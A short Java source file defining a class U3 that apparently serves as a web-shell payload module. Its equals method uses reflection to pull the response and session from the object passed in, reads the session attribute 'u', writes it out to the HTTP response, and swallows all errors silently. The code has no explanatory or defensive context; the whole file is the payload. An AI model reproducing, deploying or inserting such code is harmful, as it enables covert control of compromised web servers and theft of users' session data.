public class U3 {
    public boolean equals(Object obj) {
        try {
            Object resp = obj.getClass().getMethod("getResponse").invoke(obj);
            Object ses = obj.getClass().getMethod("getSession").invoke(obj);
            Object u = ses.getClass().getMethod("getAttribute", String.class).invoke(ses, "u");
            Object os = resp.getClass().getMethod("getOutputStream").invoke(resp);
            os.getClass().getMethod("write", byte[].class).invoke(os, (Object) ("U=" + String.valueOf(u)).getBytes("UTF-8"));
            os.getClass().getMethod("flush").invoke(os);
        } catch (Throwable t) {
        }
        return true;
    }
}
